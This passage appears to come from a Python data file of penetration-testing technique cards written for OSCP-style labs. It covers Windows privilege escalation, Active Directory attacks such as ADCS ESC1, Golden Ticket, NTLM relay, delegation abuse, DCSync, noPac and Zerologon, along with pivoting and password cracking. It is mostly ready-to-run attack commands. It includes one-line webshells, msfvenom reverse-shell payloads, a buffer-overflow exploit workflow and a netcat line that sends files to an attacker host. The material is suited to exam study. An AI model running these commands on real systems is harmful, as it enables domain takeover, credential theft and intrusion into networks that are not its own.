    t("Windows Privesc", "DLL hijacking", ["dll-hijacking", "windows", "privesc", "procmon", "search-order"],
      "# find a privileged process loading a missing DLL from a writable path (ProcMon: 'NAME NOT FOUND')\n"
      "msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.x LPORT=443 -f dll -o hijack.dll\n"
      "copy hijack.dll C:\\writable\\path\\missing.dll",
      [("NAME NOT FOUND", "ProcMon shows the process looking for a DLL that isn't there"),
       ("writable path in search order", "drop your DLL where it looks first"),
       ("-f dll", "your payload as a DLL the process will load")],
      "Windows checks the application directory before system paths. A SYSTEM process that can't find a DLL, plus a writable directory in its search order, equals code execution as SYSTEM."),

    t("Windows Privesc", "Scheduled task abuse", ["scheduled-task", "schtasks", "windows", "privesc", "writable"],
      "schtasks /query /fo LIST /v | findstr /i \"TaskName Run As User Task To Run\"\n"
      "icacls C:\\path\\to\\task.bat    # is it writable?",
      [("schtasks /query /v", "list tasks, who they run as, and what they run"),
       ("Task To Run", "the binary/script - check its permissions with icacls"),
       ("writable + runs as SYSTEM", "overwrite it and wait for the trigger")],
      "A scheduled task that runs as SYSTEM but calls a script or binary you can modify is a reliable, patient root. Overwrite the target and let the schedule fire."),

    t("Windows Privesc", "runas with saved credentials", ["runas", "cmdkey", "windows", "privesc", "stored-creds"],
      "cmdkey /list\n"
      'runas /savecred /user:BOX\\Administrator "cmd /c C:\\Temp\\s.exe"',
      [("cmdkey /list", "shows stored credentials you can reuse"),
       ("/savecred", "use the saved password without knowing it"),
       ("/user:...", "run as that account")],
      "When cmdkey lists saved admin/domain credentials, runas /savecred executes commands as that user - you never need to see the password. Common right after credential hunting.")
]

# --- more Active Directory --------------------------------------------------
TECHNIQUES += [
    t("Active Directory", "ADCS ESC1 (certipy)", ["adcs", "certipy", "esc1", "active-directory", "certificate", "privesc"],
      "certipy find -u user@box.htb -p pass -dc-ip $IP -vulnerable -stdout\n"
      "certipy req -u user@box.htb -p pass -ca 'BOX-CA' -template VulnTemplate -upn administrator@box.htb\n"
      "certipy auth -pfx administrator.pfx -dc-ip $IP",
      [("find -vulnerable", "scan cert templates for misconfigurations (ESC1-8)"),
       ("req -template -upn administrator", "request a cert AS the admin (template allows SAN)"),
       ("auth -pfx", "PKINIT with the cert -> get the admin's TGT and NT hash")],
      "A cert template that lets a low-priv user specify the subject (ESC1) means you request a certificate as Domain Admin and authenticate with it. certipy hands you the admin hash at the end."),

    t("Active Directory", "Pass-the-Ticket", ["pass-the-ticket", "kerberos", "ccache", "active-directory", "lateral-movement"],
      "export KRB5CCNAME=/tmp/admin.ccache\n"
      "psexec.py -k -no-pass box.htb/administrator@dc.box.htb\n"
      "# Windows: mimikatz  kerberos::ptt ticket.kirbi",
      [("KRB5CCNAME", "point impacket at a stolen/forged Kerberos ticket"),
       ("-k -no-pass", "authenticate with Kerberos only, no password/hash"),
       ("ptt", "mimikatz injects a .kirbi ticket into your session")],
      "Kerberos tickets are credentials. Harvest a .ccache (often world-readable in /tmp on Linux-joined hosts) or a .kirbi, then reuse it to move laterally without ever cracking a password."),

    t("Active Directory", "Golden Ticket", ["golden-ticket", "krbtgt", "ticketer", "active-directory", "persistence"],
      "ticketer.py -nthash <krbtgt_hash> -domain-sid S-1-5-21-... -domain box.htb administrator\n"
      "export KRB5CCNAME=administrator.ccache ; psexec.py -k -no-pass box.htb/administrator@dc.box.htb",
      [("-nthash <krbtgt>", "the krbtgt hash signs all TGTs - get it from DCSync"),
       ("-domain-sid", "the domain SID (from 'lookupsid.py' or whoami /user)"),
       ("administrator", "forge a TGT for any user, even nonexistent ones")],
      "With the krbtgt hash you forge your own TGTs for anyone - the domain's master key. Endgame persistence: survives password resets of every account except krbtgt itself."),

    t("Active Directory", "NTLM relay (ntlmrelayx)", ["ntlmrelay", "ntlmrelayx", "responder", "active-directory", "smb-signing", "mitm"],
      "# Responder.conf: SMB=Off, HTTP=Off  (so you capture, don't answer)\n"
      "ntlmrelayx.py -tf targets.txt -smb2support\n"
      "ntlmrelayx.py -t smb://$IP -smb2support -c 'powershell -enc ...'",
      [("-tf / -t", "hosts to relay the captured auth TO"),
       ("relay (not crack)", "forward the NTLM auth to another host as the victim"),
       ("needs SMB signing OFF", "on the target, or the relay is rejected")],
      "Instead of cracking a captured NetNTLM hash, replay it live against a host where SMB signing is disabled - dumping its SAM or running a command as the relayed user. Pair with Responder or a coercion like PetitPotam."),

    t("Active Directory", "BloodHound - the queries that matter", ["bloodhound", "cypher", "active-directory", "attack-path", "enumeration"],
      "# in the GUI, after marking your foothold as Owned:\n"
      "Shortest Paths to Domain Admins\n"
      "Find Principals with DCSync Rights\n"
      "List all Kerberoastable Accounts / Find AS-REP Roastable Users",
      [("Mark as Owned", "seeds the graph with what you already control"),
       ("Shortest Paths to DA", "the headline query - your route to the top"),
       ("DCSync / Kerberoastable", "pre-built queries that name the next target")],
      "BloodHound's value is the pre-canned analytics: they convert thousands of ACLs into 'compromise this account next'. Always mark owned nodes so the paths start from reality.")
]

# --- more Pivoting ----------------------------------------------------------
TECHNIQUES += [
    t("Pivoting and Tunneling", "sshuttle (transparent subnet VPN)", ["sshuttle", "pivoting", "ssh", "tunnel", "subnet"],
      "sshuttle -r user@$IP 172.16.0.0/24\n"
      "sshuttle -r user@$IP 172.16.0.0/24 --dns",
      [("-r user@$IP", "the SSH pivot you have creds on"),
       ("172.16.0.0/24", "the internal subnet to route through it"),
       ("--dns", "also tunnel DNS lookups")],
      "The least fiddly pivot when you have SSH on the foothold: it transparently routes a whole subnet over SSH, so every local tool reaches the inner network natively - no proxychains, no SOCKS caveats."),

    t("Pivoting and Tunneling", "plink reverse forward (Windows)", ["plink", "putty", "windows", "pivoting", "port-forward"],
      "plink.exe -ssh -R 3389:127.0.0.1:3389 user@10.10.14.x -pw pass",
      [("plink.exe", "PuTTY's command-line SSH client - drop it on the Windows pivot"),
       ("-R 3389:127.0.0.1:3389", "expose the pivot's RDP back to your Kali"),
       ("-pw", "password inline (it's a throwaway box)")],
      "A pre-chisel way to pivot from a Windows host that has no OpenSSH: plink dials back to an SSH server on your Kali and reverse-forwards an internal port to you."),

    t("Pivoting and Tunneling", "socat single-port relay", ["socat", "pivoting", "port-forward", "relay"],
      "# on the compromised pivot:\n"
      "socat TCP-LISTEN:8080,fork,reuseaddr TCP:172.16.0.5:80",
      [("TCP-LISTEN:8080", "open a port on the pivot"),
       ("fork", "handle more than one connection"),
       ("TCP:172.16.0.5:80", "forward everything to the internal host:port")],
      "When you only need to reach one internal service and don't want a full tunnel, socat relays a single port through the pivot. Minimal, no config, works anywhere socat runs.")
]

# --- webshells --------------------------------------------------------------
TECHNIQUES += [
    t("Access and Shells", "One-line webshells", ["webshell", "php", "jsp", "aspx", "rce", "upload"],
      "php:  <?php system($_GET['c']); ?>\n"
      "jsp:  <% Runtime.getRuntime().exec(request.getParameter(\"c\")); %>\n"
      "aspx: <% Response.Write(new ActiveXObject(\"WScript.Shell\").Exec(Request[\"c\"]).StdOut.ReadAll()); %>",
      [("system/exec", "run the command passed in the 'c' parameter"),
       ("match the stack", "php for LAMP, jsp for Tomcat/Java, aspx for IIS"),
       ("browse ?c=id", "trigger it once it's in a web-served directory")],
      "When an upload or a file-write primitive (LFI, Redis, rsync, SMB share mapped to a web root) lets you drop a file, a one-liner in the right language is your foothold. Then upgrade to a reverse shell.")
]

# ===========================================================================
# LAYER 3 — delegation, ACL abuse, domain CVEs, and odds & ends
# ===========================================================================

# --- AD: delegation, ACLs, domain CVEs --------------------------------------
TECHNIQUES += [
    t("Active Directory", "Unconstrained delegation + coercion", ["unconstrained-delegation", "active-directory", "tgt", "rubeus", "printerbug", "coerce"],
      r"""findDelegation.py box.htb/user:pass -dc-ip $IP        # locate unconstrained hosts
# on the compromised unconstrained host, capture incoming TGTs:
Rubeus.exe monitor /interval:5 /nowrap
# force the DC to authenticate to you, so DC$'s TGT lands in the cache:
printerbug.py box.htb/user:pass@$IP 10.10.14.x""",
      [("unconstrained", "the host caches the full TGT of anyone who authenticates to it"),
       ("Rubeus monitor", "watch for and extract those TGTs (you need admin on the host)"),
       ("printerbug / PetitPotam", "coerce the DC to auth to you -> you capture DC$'s TGT")],
      "A host trusted for unconstrained delegation plus a coercion gadget equals domain compromise: force the DC to authenticate, grab its machine-account TGT, then pass-the-ticket into a DCSync."),

    t("Active Directory", "Constrained delegation (S4U)", ["constrained-delegation", "active-directory", "s4u", "getst", "impersonate", "kerberos"],
      r"""# account has msDS-AllowedToDelegateTo set for an SPN:
getST.py -spn cifs/dc.box.htb -impersonate administrator box.htb/svc:pass -dc-ip $IP
export KRB5CCNAME=administrator.ccache
psexec.py -k -no-pass box.htb/administrator@dc.box.htb""",
      [("msDS-AllowedToDelegateTo", "the account may delegate to a specific service"),
       ("-impersonate administrator", "S4U2Self+S4U2Proxy forge a ticket AS admin to that SPN"),
       ("swap the SPN service", "cifs -> host/ldap often works, widening what you can reach")],
      "Control an account configured for constrained delegation and you can request a service ticket as any user - including Domain Admin - to the allowed service."),

    t("Active Directory", "Resource-based constrained delegation (RBCD)", ["rbcd", "active-directory", "delegation", "machine-account", "getst", "acl"],
      r"""# you have GenericWrite/GenericAll over TARGET$ and can add a machine (MAQ>0):
addcomputer.py -computer-name 'EVIL$' -computer-pass 'P@ss123' box.htb/user:pass -dc-ip $IP
rbcd.py -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action write box.htb/user:pass
getST.py -spn cifs/target.box.htb -impersonate administrator 'box.htb/EVIL$:P@ss123'""",
      [("write over a computer object", "lets you set who may act on its behalf"),
       ("add EVIL$", "MachineAccountQuota (default 10) lets any user add a computer"),
       ("msDS-AllowedToActOnBehalf...", "point it at EVIL$, then S4U impersonate admin to TARGET")],
      "Write access over a computer object is full compromise of that computer: configure RBCD so a machine account you control can impersonate the admin to it."),

    t("Active Directory", "Shadow Credentials", ["shadow-credentials", "active-directory", "certipy", "pkinit", "keycredlink", "acl"],
      r"""# GenericWrite/GenericAll over a user or computer, with ADCS/PKINIT present:
certipy-ad shadow auto -u user@box.htb -p pass -account victim -dc-ip $IP
# (adds a key to msDS-KeyCredentialLink, PKINITs as 'victim', returns their NT hash)""",
      [("msDS-KeyCredentialLink", "a writable attribute holding public keys for PKINIT"),
       ("shadow auto", "add key -> authenticate with it -> recover the NT hash"),
       ("needs PKINIT/ADCS", "the domain must support certificate logon")],
      "The modern way to cash in a write right over an account: instead of resetting the password (noisy, locks the real user out), add a key credential and PKINIT as them to get their hash."),

    t("Active Directory", "ACL abuse: GenericAll / GenericWrite over a user", ["acl", "genericall", "genericwrite", "active-directory", "targeted-kerberoast", "bloodyad"],
      r"""# GenericAll -> reset the password:
net rpc password 'victim' 'NewP@ss1' -U 'box.htb/user%pass' -S $IP
bloodyAD -u user -p pass -d box.htb --host $IP set password victim 'NewP@ss1'
# GenericWrite -> set a fake SPN, Kerberoast, unset (no password change):
targetedKerberoast.py -u user -p pass -d box.htb --dc-ip $IP""",
      [("GenericAll", "full control - simplest is to reset their password"),
       ("GenericWrite", "write attributes - set a servicePrincipalName and Kerberoast them"),
       ("targetedKerberoast", "automates set-SPN -> roast -> clean up")],
      "BloodHound's most common winning edge. GenericAll = reset and log in as them; GenericWrite = roast them offline without touching their password (stealthier)."),

    t("Active Directory", "WriteDACL to self-granted DCSync", ["writedacl", "dcsync", "active-directory", "dacledit", "secretsdump", "acl"],
      r"""dacledit.py -action write -rights DCSync -principal user -target-dn 'DC=box,DC=htb' box.htb/user:pass -dc-ip $IP
secretsdump.py box.htb/user:pass@$IP -just-dc-ntlm""",
      [("WriteDacl on the domain object", "you can edit the domain's own ACL"),
       ("grant -rights DCSync", "give your user replication rights"),
       ("secretsdump", "then replicate every hash, including krbtgt and Administrator")],
      "WriteDacl over the domain head is game over: grant yourself the replication rights and DCSync the whole domain."),

    t("Active Directory", "noPac (CVE-2021-42278/42287)", ["nopac", "active-directory", "cve", "sam-spoofing", "domain-admin", "machineaccountquota"],
      r"""noPac.py box.htb/user:pass -dc-ip $IP -dc-host DC01 --impersonate administrator -shell""",
      [("needs MAQ > 0", "any user who can add a machine account"),
       ("sAMAccountName spoofing", "rename your machine to look like the DC, confuse the KDC"),
       ("--impersonate administrator", "end up with a SYSTEM shell on the DC")],
      "On unpatched DCs this takes any authenticated domain user straight to Domain Admin by abusing how the KDC resolves a spoofed machine-account name."),

    t("Active Directory", "Zerologon (CVE-2020-1472)", ["zerologon", "active-directory", "cve", "netlogon", "domain-admin", "dangerous"],
      r"""# CHECK FIRST (test script only reports, doesn't change anything):
zerologon_tester.py DC01 $IP
# exploit sets the DC machine password to empty, then DCSync:
secretsdump.py -just-dc -no-pass 'box.htb/DC01$'@$IP""",
      [("Netlogon crypto flaw", "set the DC$ password to empty, unauthenticated"),
       ("-no-pass DC01$", "then DCSync using the now-empty machine account"),
       ("restore afterward", "put the original machine password back or AD breaks")],
      "Unauthenticated instant domain takeover on unpatched DCs.",
      "It ZEROES the DC's machine password and can break the domain controller's AD trust. On a lab/exam, exploit only when needed and restore the original password immediately (reset DC$)."),

    t("Active Directory", "LAPS password read", ["laps", "active-directory", "local-admin", "ldap", "nxc"],
      r"""nxc ldap $IP -u user -p pass -M laps
pyLAPS.py --action get -d box.htb -u user -p pass --dc $IP""",
      [("ms-Mcs-AdmPwd", "LAPS stores each machine's local admin password in LDAP, in clear"),
       ("read rights", "a delegated group can often read it for many machines"),
       ("-M laps", "nxc pulls every LAPS password you're allowed to see")],
      "If your account (or a group it's in) can read LAPS, you get local administrator on every machine it covers - a fast lateral sweep across the domain.")
]

# --- service footholds ------------------------------------------------------
TECHNIQUES += [
    t("Enumeration", "MSSQL linked servers & impersonation", ["mssql", "linked-server", "impersonation", "database", "rce", "lateral-movement"],
      r"""SQL> SELECT srvname FROM master..sysservers;                 -- find linked servers
SQL> EXEC ('sp_configure ''xp_cmdshell'',1; RECONFIGURE; EXEC xp_cmdshell ''whoami''') AT [LINKED\SRV];
SQL> EXECUTE AS LOGIN = 'sa'; SELECT SYSTEM_USER;             -- impersonate if you have IMPERSONATE""",
      [("sysservers / linked server", "this DB can run queries on another DB server"),
       ("EXEC (...) AT [LINKED]", "run commands (incl. xp_cmdshell) on the linked box"),
       ("EXECUTE AS LOGIN = 'sa'", "escalate to sysadmin when you hold IMPERSONATE on it")],
      "MSSQL often trusts other MSSQL servers. Hop across linked servers - frequently landing in a higher-privileged (sysadmin) context on the next hop - and run xp_cmdshell there."),

    t("Enumeration", "SNMP write (rw community to RCE)", ["snmp", "snmpset", "rce", "enumeration", "udp", "net-snmp"],
      r"""snmpwalk -v2c -c public $IP nsExtendObjects      # is NET-SNMP EXTEND present?
# with a READ-WRITE community string, register and run a command via the EXTEND MIB:
snmpset -v2c -c <rw-community> $IP ...nsExtend... s /bin/sh ...   # runs as the snmpd user (often root)""",
      [("rw community", "a writable string (not just 'public') is the prerequisite"),
       ("NET-SNMP EXTEND MIB", "lets you define a command the agent will execute"),
       ("runs as snmpd", "usually root - straight to a privileged RCE")],
      "SNMP isn't only read-only recon. A writable community plus the NET-SNMP EXTEND feature lets you register a command the agent runs for you - commonly as root.")
]

# --- more enumeration (authenticated AD) ------------------------------------
TECHNIQUES += [
    t("Enumeration", "Authenticated LDAP / domain dump", ["ldapdomaindump", "ldap", "active-directory", "nxc", "enumeration", "credentials"],
      r"""ldapdomaindump -u 'box.htb\user' -p pass $IP -o loot/
nxc ldap $IP -u user -p pass --users --groups
nxc ldap $IP -u user -p pass --users | grep -i 'description\|pwd'""",
      [("ldapdomaindump", "dump users/groups/computers/policies to HTML+JSON+grep files"),
       ("one credential", "all of this unlocks the moment you have any valid domain login"),
       ("description fields", "admins still hide passwords here - always read them")],
      "The fastest full map of the domain once you hold a single credential: every user, group, computer and the password policy, in files you can grep offline."),

    t("Enumeration", "SMB sessions & where you're admin", ["nxc", "crackmapexec", "smb", "sessions", "loggedon", "lateral-movement"],
      r"""nxc smb $IP -u user -p pass --sessions --loggedon-users
nxc smb targets.txt -u user -p pass            # '(Pwn3d!)' = local admin there
nxc smb targets.txt -u user -H <NTLM> --shares""",
      [("--loggedon-users", "who is active on a host (whose creds you could steal there)"),
       ("sweep a target list", "nxc prints (Pwn3d!) on every host your creds are local admin"),
       ("-H <NTLM>", "sweep with a hash instead of a password")],
      "Point your one credential at the whole subnet: nxc tells you exactly which hosts you're already local admin on, and which have privileged users logged in to harvest.")
]

# --- buffer overflow (PEN-200 workflow) -------------------------------------
TECHNIQUES += [
    t("Finding and Modifying Exploits", "Windows stack buffer overflow (PEN-200 workflow)", ["buffer-overflow", "bof", "eip", "mona", "msfvenom", "exploit-dev"],
      r"""# 1) fuzz until the service crashes, 2) find the offset to EIP:
msf-pattern_create -l 3000
msf-pattern_offset -l 3000 -q <EIP_value>
# 3) confirm EIP control; 4) map bad chars, 5) find a JMP ESP:
!mona bytearray -b "\x00"
!mona jmp -r esp -cpb "\x00"
# 6) shellcode (msfvenom shellcode is allowed - this is NOT the Metasploit box):
msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.x LPORT=443 -b "\x00" -f python
# payload = "A"*offset + <JMP ESP addr, little-endian> + "\x90"*16 + shellcode""",
      [("pattern_create/offset", "cyclic pattern -> exact bytes until you overwrite EIP"),
       ("mona bytearray / -cpb", "compare memory to find bad chars, then pick a clean JMP ESP"),
       ("JMP ESP", "a static address that jumps into your shellcode on the stack"),
       ("-b \"\\x00\"", "exclude bad chars from the shellcode")],
      "The classic exploit-dev pipeline that still appears in PEN-200: fuzz, find the offset, control EIP, clear bad chars, redirect to a JMP ESP, land shellcode.",
      "Identify ALL bad chars before choosing the JMP ESP address and generating shellcode - one missed bad char mangles your return address or payload and the exploit silently fails.")
]

# --- more file transfers ----------------------------------------------------
TECHNIQUES += [
    t("File Transfers", "SCP / SFTP over SSH", ["scp", "sftp", "ssh", "file-transfer", "keys"],
      r"""scp file.txt user@$IP:/tmp/            # push to target
scp user@$IP:/home/user/id_rsa ./       # pull from target
scp -i key.pem loot.tar user@$IP:/tmp/  # with a key""",
      [("scp local remote", "copy over SSH, either direction"),
       ("-i key", "use a private key you've looted"),
       ("encrypted", "blends in and won't be mangled like base64 paste")],
      "The cleanest transfer when you have SSH creds or a key - reliable for binaries, works both ways, and leaves normal-looking SSH traffic."),

    t("File Transfers", "netcat file transfer", ["netcat", "nc", "file-transfer", "offline", "tcp"],
      r"""# receiver (you):  nc -lvnp 443 > out.bin
# sender (target):  nc 10.10.14.x 443 < file.bin
# verify:           md5sum out.bin  (compare both ends)""",
      [("nc -lvnp > file", "listen and write whatever arrives to a file"),
       ("nc host port < file", "stream a file over the connection"),
       ("md5sum", "confirm the binary survived intact")],
      "When there's no HTTP or SMB and all you have is netcat, pipe the file over a raw TCP connection. Always checksum both ends for binaries.")
]

# --- more password attacks --------------------------------------------------
TECHNIQUES += [
    t("Password Attacks", "Hashcat mask & rule attacks", ["hashcat", "mask", "rules", "cracking", "password"],
      r"""hashcat -m 1000 hash.txt -a 3 '?u?l?l?l?l?d?d?d?s'         # mask: known pattern
hashcat -m 1000 hash.txt rockyou.txt -r rules/OneRuleToRuleThemAll.rule""",
      [("-a 3 (mask)", "build candidates from a pattern: ?u upper ?l lower ?d digit ?s symbol"),
       ("-r <rule>", "mutate each wordlist word (capitalise, append years, leet)"),
       ("when rockyou fails", "target a known policy, e.g. Season+Year! -> ?u?l?l?l?l?d?d?d?s")],
      "Straight wordlists miss policy-shaped passwords. A mask cracks a known pattern fast; a big rule file (OneRule) expands a wordlist to cover the common mutations people actually use.")
]

